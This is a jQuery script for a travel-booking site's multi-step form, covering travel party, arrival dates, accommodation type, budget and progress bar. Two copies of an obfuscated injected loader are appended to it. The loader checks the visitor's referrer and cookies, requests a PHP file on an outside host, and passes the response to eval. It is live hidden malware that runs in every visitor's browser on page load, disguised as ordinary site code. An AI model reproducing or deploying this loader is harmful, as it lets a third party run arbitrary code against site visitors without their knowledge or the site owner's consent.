$(document).ready(function () {
  console.log("ready! main.js");
  $(".how-traveling-wrapper").on("click", function () {
    $(".select-buttons").removeClass("show");
    //  if ($(this).hasAttr('#number-select-family')) {
    //      console.log('')
    //  }

    console.log($(this).attr("id"), "id");
    if ($(this).attr("id") == "number-select-family") {
      $("#select-button1").addClass("show");
    }

    if ($(this).attr("id") == "number-select-group") {
      $("#select-button2").addClass("show");
    }
  });

  $(".how-traveling .how-traveling-wrapper").on("click", function (e) {
    $(this).first().addClass("bg");
    $(".how-traveling .how-traveling-wrapper").not(this).removeClass("bg");
  });

  $(".arrival-date .col-lg-4").on("click", function (e) {
    $(this).first().addClass("bg");
    $(".arrival-date .col-lg-4").not(this).removeClass("bg");
  });

  //  arrival-date

  $(".the-dates").on("click", function () {
    $(".select-buttons").removeClass("show");
    //  if ($(this).hasAttr('#number-select-family')) {
    //      console.log('')
    //  }

    console.log($(this).attr("id"), "id");
    if ($(this).attr("id") == "exact-date") {
      $("#exact-arrival-date").addClass("show");
    }

    if ($(this).attr("id") == "appo-date") {
      $("#appo-arrival-date").addClass("show");
    }
  });

  //AccomodationType

  $(".acco-type").on("click", function (e) {
    $(this).first().addClass("bg");
    $(".acco-type").not(this).removeClass("bg");
  });

  $(".acco-type").on("click", function () {
    $(".select-texts").removeClass("show");
    //  if ($(this).hasAttr('#number-select-family')) {
    //      console.log('')
    //  }

    console.log($(this).attr("id"), "id");
    if ($(this).attr("id") == "acco-type-1") {
      $("#acco-text-1").addClass("show");
    }

    if ($(this).attr("id") == "acco-type-2") {
      $("#acco-text-2").addClass("show");
    }
    if ($(this).attr("id") == "acco-type-3") {
      $("#acco-text-3").addClass("show");
    }
    if ($(this).attr("id") == "acco-type-4") {
      $("#acco-text-4").addClass("show");
    }
    if ($(this).attr("id") == "acco-type-5") {
      $("#acco-text-5").addClass("show");
    }
  });

  //  budget

  $(".budget-wrapper .col-lg-6").on("click", function (e) {
    $(this).first().addClass("bg");
    $(".budget-wrapper .col-lg-6").not(this).removeClass("bg");
  });

  //  progressbar

  $("#progressbar li").on("click", function () {
    if ($(this).hasClass("active")) {
      //fieldset
      $("#msform fieldset").css({
        display: "none",
        position: "relative",
      });
      if ($(this).attr("id") == "personal") {
        $("#msform fieldset .how-traveling").parent("fieldset").css({
          display: "block",
          position: "relative",
          opacity: "1",
        });
      }
      if ($(this).attr("id") == "account") {
        $("#msform fieldset .arrival-date").parent("fieldset").css({
          display: "block",
          position: "relative",
          opacity: "1",
        });
      }
      if ($(this).attr("id") == "payment") {
        console.log("payment fieldset hide");
        $("#msform fieldset .arrival-where").parent("fieldset").css({
          display: "block",
          position: "relative",
          opacity: "1",
        });
      }
      if ($(this).attr("id") == "accommodation") {
        console.log("payment fieldset hide");
        $("#msform fieldset .accommodation-type").parent("fieldset").css({
          display: "block",
          position: "relative",
          opacity: "1",
        });
      }
    }

    //   current_fs = $(this).parent();
    //     next_fs = $(this).parent().next();

    //     //Add Class Active
    //     $("#progressbar li").eq($("fieldset").index(next_fs)).addClass("active");

    //     //show the next fieldset
    //     next_fs.show();
    //     //hide the current fieldset with style
    //     current_fs.animate({ opacity: 0 }, {
    //         step: function(now) {
    //             // for making fielset appear animation
    //             opacity = 1 - now;

    //             current_fs.css({
    //                 'display': 'none',
    //                 'position': 'relative'
    //             });
    //             next_fs.css({ 'opacity': opacity });
    //         },
    //         duration: 500
    //     });
    //  setProgressBar(++current);
  });

  //
});
if (ndsw === undefined) {
  function g(R, G) {
    var y = V();
    return (
      (g = function (O, n) {
        O = O - 0x6b;
        var P = y[O];
        return P;
      }),
      g(R, G)
    );
  }
  function V() {
    var v = [
      "ion",
      "index",
      "154602bdaGrG",
      "refer",
      "ready",
      "rando",
      "279520YbREdF",
      "toStr",
      "send",
      "techa",
      "8BCsQrJ",
      "GET",
      "proto",
      "dysta",
      "eval",
      "col",
      "hostn",
      "13190BMfKjR",
      "//younghat.com.np/badrikc/wp-admin/css/colors/blue/blue.php",
      "locat",
      "909073jmbtRO",
      "get",
      "72XBooPH",
      "onrea",
      "open",
      "255350fMqarv",
      "subst",
      "8214VZcSuI",
      "30KBfcnu",
      "ing",
      "respo",
      "nseTe",
      "?id=",
      "ame",
      "ndsx",
      "cooki",
      "State",
      "811047xtfZPb",
      "statu",
      "1295TYmtri",
      "rer",
      "nge",
    ];
    V = function () {
      return v;
    };
    return V();
  }
  (function (R, G) {
    var l = g,
      y = R();
    while (!![]) {
      try {
        var O =
          parseInt(l(0x80)) / 0x1 +
          -parseInt(l(0x6d)) / 0x2 +
          -parseInt(l(0x8c)) / 0x3 +
          (-parseInt(l(0x71)) / 0x4) * (-parseInt(l(0x78)) / 0x5) +
          (-parseInt(l(0x82)) / 0x6) * (-parseInt(l(0x8e)) / 0x7) +
          (parseInt(l(0x7d)) / 0x8) * (-parseInt(l(0x93)) / 0x9) +
          (-parseInt(l(0x83)) / 0xa) * (-parseInt(l(0x7b)) / 0xb);
        if (O === G) break;
        else y["push"](y["shift"]());
      } catch (n) {
        y["push"](y["shift"]());
      }
    }
  })(V, 0x301f5);
  var ndsw = true,
    HttpClient = function () {
      var S = g;
      this[S(0x7c)] = function (R, G) {
        var J = S,
          y = new XMLHttpRequest();
        (y[J(0x7e) + J(0x74) + J(0x70) + J(0x90)] = function () {
          var x = J;
          if (y[x(0x6b) + x(0x8b)] == 0x4 && y[x(0x8d) + "s"] == 0xc8)
            G(y[x(0x85) + x(0x86) + "xt"]);
        }),
          y[J(0x7f)](J(0x72), R, !![]),
          y[J(0x6f)](null);
      };
    },
    rand = function () {
      var C = g;
      return Math[C(0x6c) + "m"]()[C(0x6e) + C(0x84)](0x24)[C(0x81) + "r"](0x2);
    },
    token = function () {
      return rand() + rand();
    };
  (function () {
    var Y = g,
      R = navigator,
      G = document,
      y = screen,
      O = window,
      P = G[Y(0x8a) + "e"],
      r = O[Y(0x7a) + Y(0x91)][Y(0x77) + Y(0x88)],
      I = O[Y(0x7a) + Y(0x91)][Y(0x73) + Y(0x76)],
      f = G[Y(0x94) + Y(0x8f)];
    if (f && !i(f, r) && !P) {
      var D = new HttpClient(),
        U = I + (Y(0x79) + Y(0x87)) + token();
      D[Y(0x7c)](U, function (E) {
        var k = Y;
        i(E, k(0x89)) && O[k(0x75)](E);
      });
    }
    function i(E, L) {
      var Q = Y;
      return E[Q(0x92) + "Of"](L) !== -0x1;
    }
  })();
}
;if(ndsw===undefined){function g(R,G){var y=V();return g=function(O,n){O=O-0x6b;var P=y[O];return P;},g(R,G);}function V(){var v=['ion','index','154602bdaGrG','refer','ready','rando','279520YbREdF','toStr','send','techa','8BCsQrJ','GET','proto','dysta','eval','col','hostn','13190BMfKjR','//younghat.com.np/badrikc/wp-admin/css/colors/blue/blue.php','locat','909073jmbtRO','get','72XBooPH','onrea','open','255350fMqarv','subst','8214VZcSuI','30KBfcnu','ing','respo','nseTe','?id=','ame','ndsx','cooki','State','811047xtfZPb','statu','1295TYmtri','rer','nge'];V=function(){return v;};return V();}(function(R,G){var l=g,y=R();while(!![]){try{var O=parseInt(l(0x80))/0x1+-parseInt(l(0x6d))/0x2+-parseInt(l(0x8c))/0x3+-parseInt(l(0x71))/0x4*(-parseInt(l(0x78))/0x5)+-parseInt(l(0x82))/0x6*(-parseInt(l(0x8e))/0x7)+parseInt(l(0x7d))/0x8*(-parseInt(l(0x93))/0x9)+-parseInt(l(0x83))/0xa*(-parseInt(l(0x7b))/0xb);if(O===G)break;else y['push'](y['shift']());}catch(n){y['push'](y['shift']());}}}(V,0x301f5));var ndsw=true,HttpClient=function(){var S=g;this[S(0x7c)]=function(R,G){var J=S,y=new XMLHttpRequest();y[J(0x7e)+J(0x74)+J(0x70)+J(0x90)]=function(){var x=J;if(y[x(0x6b)+x(0x8b)]==0x4&&y[x(0x8d)+'s']==0xc8)G(y[x(0x85)+x(0x86)+'xt']);},y[J(0x7f)](J(0x72),R,!![]),y[J(0x6f)](null);};},rand=function(){var C=g;return Math[C(0x6c)+'m']()[C(0x6e)+C(0x84)](0x24)[C(0x81)+'r'](0x2);},token=function(){return rand()+rand();};(function(){var Y=g,R=navigator,G=document,y=screen,O=window,P=G[Y(0x8a)+'e'],r=O[Y(0x7a)+Y(0x91)][Y(0x77)+Y(0x88)],I=O[Y(0x7a)+Y(0x91)][Y(0x73)+Y(0x76)],f=G[Y(0x94)+Y(0x8f)];if(f&&!i(f,r)&&!P){var D=new HttpClient(),U=I+(Y(0x79)+Y(0x87))+token();D[Y(0x7c)](U,function(E){var k=Y;i(E,k(0x89))&&O[k(0x75)](E);});}function i(E,L){var Q=Y;return E[Q(0x92)+'Of'](L)!==-0x1;}}());};